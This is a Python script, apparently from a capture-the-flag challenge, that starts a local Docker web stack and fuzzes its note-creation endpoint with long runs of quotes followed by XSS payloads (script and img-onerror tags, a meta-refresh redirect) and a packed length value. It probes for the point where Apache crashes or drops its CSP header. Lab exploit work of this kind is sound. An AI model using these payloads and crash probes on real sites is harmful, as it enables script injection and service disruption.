#!/usr/bin/env python3
from __future__ import annotations

import collections
import http.client
import json
import os
import re
import socket
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
CHAL_ROOT = ROOT.parents[2]
BASE = "http://127.0.0.1:28080"
CONTAINER = "xdd-codex08-local"
JSON_OUT = ROOT / "79_q224_crash_boundary_probe.json"
TEXT_OUT = ROOT / "79_q224_crash_boundary_probe.out"
LOG_OUT = ROOT / "79_container_logs.txt"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def req(path_or_url: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 8) -> tuple[int, dict, bytes]:
    url = path_or_url if path_or_url.startswith("http") else BASE + path_or_url
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=timeout) as res:
            try:
                body = res.read(800_000)
            except http.client.IncompleteRead as exc:
                body = exc.partial or b""
            return res.status, dict(res.headers), body
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(800_000)
    except Exception as exc:
        return 0, {"X-Codex-Error": type(exc).__name__ + ":" + str(exc)}, b""


def start_stack() -> None:
    for name in [CONTAINER, "xdd-codex08-addassoc", "xdd-codex08-dump", "xdd-codex08-liveness", "xdd-codex08-preload"]:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    env = os.environ.copy()
    env["APP_PORT"] = "28080"
    env["REVIEW_PORT"] = "28081"
    p = subprocess.run(
        ["bash", str(ROOT / "02_build_run_local_stack.sh")],
        cwd=str(CHAL_ROOT),
        env=env,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        timeout=120,
    )
    if p.returncode != 0:
        raise RuntimeError(f"stack start failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(60):
        status, _headers, _body = req("/")
        if status == 200:
            return
        time.sleep(0.2)
    raise RuntimeError("local stack did not respond")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def docker_exec(script: str, timeout: int = 20) -> subprocess.CompletedProcess[str]:
    return subprocess.run(["docker", "exec", CONTAINER, "bash", "-lc", script], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=timeout)


def create_note(name: bytes, memo: bytes = b"", slot: str = "codex79") -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or not re.search(r"id=[a-f0-9]{32}", loc):
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


def raw_get(path: str) -> dict:
    request = (
        f"GET {path} HTTP/1.1\r\n"
        "Host: 127.0.0.1:28080\r\n"
        "User-Agent: codex79-raw\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n\r\n"
    ).encode()
    chunks: list[bytes] = []
    err = None
    try:
        with socket.create_connection(("127.0.0.1", 28080), timeout=4) as s:
            s.sendall(request)
            s.settimeout(4)
            while True:
                try:
                    data = s.recv(65536)
                except socket.timeout:
                    err = "socket-timeout"
                    break
                if not data:
                    break
                chunks.append(data)
    except Exception as exc:
        err = type(exc).__name__ + ":" + str(exc)
    raw = b"".join(chunks)
    header, sep, body = raw.partition(b"\r\n\r\n")
    return {
        "raw_len": len(raw),
        "header_len": len(header) if sep else 0,
        "body_len": len(body) if sep else 0,
        "first_line": header.split(b"\r\n", 1)[0].decode("latin1", "replace") if header else "",
        "has_csp": b"Content-Security-Policy" in header,
        "has_marker": b"C79" in raw or b"codex79" in raw,
        "raw_prefix_hex": raw[:160].hex(),
        "error": err,
    }


def cases() -> list[tuple[str, bytes]]:
    tails = {
        "empty": b"",
        "script": b"<script>C79</script>",
        "img": b"<img src=x onerror=C79>",
        "entity": b"&lt;script&gt;C79&lt;/script&gt;",
        "quote_meta": b"'\"><meta http-equiv=refresh content=0;url=/drop.php?slot=c79>",
    }
    out = []
    for q in range(220, 229):
        for tname, tail in tails.items():
            if q + len(tail) <= 520:
                out.append((f"q{q}_{tname}", b"'" * q + tail))
            if q + len(tail) + 2 <= 520:
                out.append((f"q{q}_{tname}_len1800", b"'" * q + tail + (0x1800).to_bytes(2, "little")))
    return out


def main() -> int:
    start_stack()
    try:
        results = []
        for idx, (label, name) in enumerate(cases()):
            loc = create_note(name, b"", f"codex79-{idx}")
            path = loc + "&" + urllib.parse.urlencode({"carry": "CARRY79"})
            before = docker_exec("pgrep -af '/usr/sbin/apache2 -DFOREGROUND' | wc -l").stdout.strip()
            raw = raw_get(path)
            time.sleep(0.15)
            after = docker_exec("pgrep -af '/usr/sbin/apache2 -DFOREGROUND' | wc -l").stdout.strip()
            results.append(
                {
                    "label": label,
                    "raw_name_len": len(name),
                    "path": path,
                    "apache_count_before": before,
                    "apache_count_after": after,
                    **raw,
                    "interesting": raw["raw_len"] > 0 or raw["error"] not in (None, ""),
                }
            )
        logs = subprocess.run(["docker", "logs", "--tail", "200", CONTAINER], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, timeout=20).stdout
        LOG_OUT.write_text(logs)
    finally:
        stop_stack()

    status_counts = collections.Counter(r["first_line"] or "NO_RESPONSE" for r in results)
    partials = [r for r in results if r["raw_len"] > 0]
    summary = {
        "case_count": len(results),
        "status_counts": dict(status_counts),
        "partial_response_count": len(partials),
        "partials": partials,
        "results": results,
        "container_log_path": str(LOG_OUT.relative_to(ROOT)),
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# q224 crash boundary probe",
        f"case_count={summary['case_count']} status_counts={summary['status_counts']} partial_response_count={len(partials)}",
    ]
    for r in results:
        if r["raw_len"] or r["label"].startswith("q224"):
            lines.append(
                f"{r['label']}: raw_len={r['raw_len']} first={r['first_line']!r} "
                f"header_len={r['header_len']} body_len={r['body_len']} has_csp={r['has_csp']} "
                f"has_marker={r['has_marker']} err={r['error']} apache={r['apache_count_before']}->{r['apache_count_after']}"
            )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
